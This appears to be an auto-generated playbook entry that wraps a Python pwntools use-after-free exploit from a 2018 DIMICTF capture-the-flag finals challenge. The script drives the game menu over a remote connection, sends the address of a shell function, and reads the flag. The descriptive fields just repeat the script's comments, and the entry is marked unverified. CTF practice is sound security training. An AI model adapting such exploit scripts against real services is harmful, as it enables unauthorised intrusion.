# exploit uaf

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-17983A541FA343D5`
> Repository: junhoyeo/WriteUps
> Original path: CTF-2018/DIMICTF-finals/exploits/exploit-uaf.py
> Source: https://github.com/junhoyeo/WriteUps/blob/afd2e4cc514cf5b82097acc5b35c55cfc99bf937/CTF-2018/DIMICTF-finals/exploits/exploit-uaf.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 2018
**Difficulty:** 

## Description

menu set damage to 100 menu fight menu hit receive output

## Concept

menu set damage to 100 menu fight menu hit receive output

## Objective

Use the documented exploit uaf script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- exploit uaf
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

menu set damage to 100 menu fight menu hit receive output

**Expected:** The script's inputs and assumptions match the target.

### exploitation: exploit uaf

Run the documented exploit uaf script with challenge-specific values.

```python
from pwn import *
binary_path = './uaf'
e = ELF(binary_path)
binsh_addr = e.symbols['binsh']
log.info('binsh : ' + hex(binsh_addr))
r = remote('{target_ip}', 10101)
print r.recv()
print r.recv()[1:]
# menu
r.sendline('2')
log.info(2)
print r.recv()
r.sendline('100')
log.info(100)
# set damage to 100
print r.recv()
print r.recv()[1:]    
# menu
r.sendline('1')
log.info(1)
print r.recv()
print r.recv()[1:]
# fight menu
r.sendline('1')
log.info(1)
# hit
print r.recv()
print r.recv()[1:]
# receive output
r.sendline(p32(binsh_addr))
log.info(p32(binsh_addr))
print r.recv()
print r.recv()[1:]    
# menu
r.sendline('1')
log.info(1)
flag = r.recv()
print flag
log.info('FLAG : ' + flag)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `junhoyeo/WriteUps`
- Path: `CTF-2018/DIMICTF-finals/exploits/exploit-uaf.py`
- Commit: `afd2e4cc514cf5b82097acc5b35c55cfc99bf937`
- URL: https://github.com/junhoyeo/WriteUps/blob/afd2e4cc514cf5b82097acc5b35c55cfc99bf937/CTF-2018/DIMICTF-finals/exploits/exploit-uaf.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
